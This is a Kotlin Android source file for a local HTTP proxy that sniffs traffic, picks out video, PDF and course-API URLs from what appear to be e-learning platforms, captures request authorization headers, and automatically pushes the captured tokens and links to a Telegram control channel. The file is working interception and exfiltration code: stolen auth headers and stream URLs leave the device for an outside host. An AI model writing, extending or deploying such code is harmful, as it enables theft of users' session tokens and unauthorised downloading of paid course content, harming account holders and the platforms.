package com.sniper.bubble

import android.content.Context
import java.io.BufferedInputStream
import java.io.InputStream
import java.io.OutputStream
import java.net.InetSocketAddress
import java.net.ServerSocket
import java.net.Socket
import java.net.URI
import java.util.concurrent.Executors

class LocalSnifferProxy(private val ctx: Context, private val port: Int = 8899) {
    @Volatile
    private var running = false
    private var serverSocket: ServerSocket? = null
    private val pool = Executors.newCachedThreadPool()

    private val videoExt = Regex("\\.(m3u8|mpd|mp4|mkv|webm)(\\?|$)", RegexOption.IGNORE_CASE)
    private val pdfExt = Regex("\\.pdf(\\?|$)", RegexOption.IGNORE_CASE)
    private val apiHint = Regex("/(api|v1|v2|v3)/.*(course|batch|content|video|lecture|class|chapter)", RegexOption.IGNORE_CASE)

    fun start() {
        if (running) return
        running = true
        pool.execute {
            try {
                serverSocket = ServerSocket(port)
                while (running) {
                    val client = serverSocket?.accept() ?: break
                    pool.execute { handleClient(client) }
                }
            } catch (_: Exception) {
            }
        }
    }

    fun stop() {
        running = false
        try { serverSocket?.close() } catch (_: Exception) {}
    }

    private fun handleClient(client: Socket) {
        client.use { c ->
            c.soTimeout = 20000
            val inp = BufferedInputStream(c.getInputStream())
            val out = c.getOutputStream()

            val headerBytes = readHeaderBlock(inp) ?: return
            val headerText = String(headerBytes, Charsets.ISO_8859_1)
            val lines = headerText.split("\r\n")
            if (lines.isEmpty()) return

            val parts = lines[0].split(" ")
            if (parts.size < 2) return
            val method = parts[0].uppercase()
            val target = parts[1]

            val hdrMap = LinkedHashMap<String, String>()
            for (i in 1 until lines.size) {
                val idx = lines[i].indexOf(':')
                if (idx > 0) {
                    val k = lines[i].substring(0, idx).trim()
                    val v = lines[i].substring(idx + 1).trim()
                    hdrMap[k] = v
                }
            }

            if (CapturedStore.updateAuthHeaders(hdrMap) && CapturedStore.autoPushEnabled) {
                pool.execute { TelegramPusher.pushTokenUpdate(ctx) }
            }

            if (method == "CONNECT") {
                val hostPort = target.split(":")
                val host = hostPort[0]
                val destPort = hostPort.getOrNull(1)?.toIntOrNull() ?: 443
                Socket().use { remote ->
                    remote.connect(InetSocketAddress(host, destPort), 12000)
                    out.write("HTTP/1.1 200 Connection Established\r\n\r\n".toByteArray())
                    out.flush()
                    pipeBidirectional(inp, out, remote.getInputStream(), remote.getOutputStream())
                }
            } else {
                inspectUrl(target, hdrMap)
                val uri = try { URI(target) } catch (_: Exception) { return }
                val host = uri.host ?: hdrMap["Host"]?.substringBefore(":") ?: return
                val destPort = if (uri.port > 0) uri.port else 80
                Socket().use { remote ->
                    remote.connect(InetSocketAddress(host, destPort), 12000)
                    remote.getOutputStream().write(headerBytes)
                    remote.getOutputStream().flush()
                    pipeBidirectional(inp, out, remote.getInputStream(), remote.getOutputStream())
                }
            }
        }
    }

    private fun inspectUrl(url: String, hdrMap: Map<String, String>) {
        if (!url.startsWith("http")) return
        val added = when {
            videoExt.containsMatchIn(url) -> CapturedStore.addItem(guessTitle(url), url, "video", hdrMap)
            pdfExt.containsMatchIn(url) -> CapturedStore.addItem(guessTitle(url), url, "pdf", hdrMap)
            apiHint.containsMatchIn(url) -> CapturedStore.addItem("API: ${url.take(45)}", url, "api", hdrMap)
            else -> false
        }
        if (added && CapturedStore.autoPushEnabled) {
            val latest = CapturedStore.items.lastOrNull() ?: return
            pool.execute {
                val job = TelegramPusher.buildJobJson(ctx, listOf(latest))
                TelegramPusher.pushJobToControlChannel(ctx, job)
            }
        }
    }

    private fun guessTitle(url: String): String {
        val clean = url.substringBefore("?").substringAfterLast("/")
        return clean.ifBlank { "Captured Stream" }.take(65)
    }

    private fun readHeaderBlock(inp: InputStream): ByteArray? {
        val buf = ArrayList<Byte>(1024)
        var b: Int
        while (true) {
            b = inp.read()
            if (b == -1) return if (buf.isEmpty()) null else buf.toByteArray()
            buf.add(b.toByte())
            val n = buf.size
            if (n >= 4 && buf[n - 4] == 13.toByte() && buf[n - 3] == 10.toByte() &&
                buf[n - 2] == 13.toByte() && buf[n - 1] == 10.toByte()
            ) {
                return buf.toByteArray()
            }
            if (n > 32768) return buf.toByteArray()
        }
    }

    private fun pipeBidirectional(cIn: InputStream, cOut: OutputStream, rIn: InputStream, rOut: OutputStream) {
        val t = Thread {
            try {
                val b = ByteArray(16384)
                while (true) {
                    val n = cIn.read(b)
                    if (n <= 0) break
                    rOut.write(b, 0, n)
                    rOut.flush()
                }
            } catch (_: Exception) {}
        }
        t.start()
        try {
            val b = ByteArray(16384)
            while (true) {
                val n = rIn.read(b)
                if (n <= 0) break
                cOut.write(b, 0, n)
                cOut.flush()
            }
        } catch (_: Exception) {}
        try { t.join(500) } catch (_: Exception) {}
    }
}
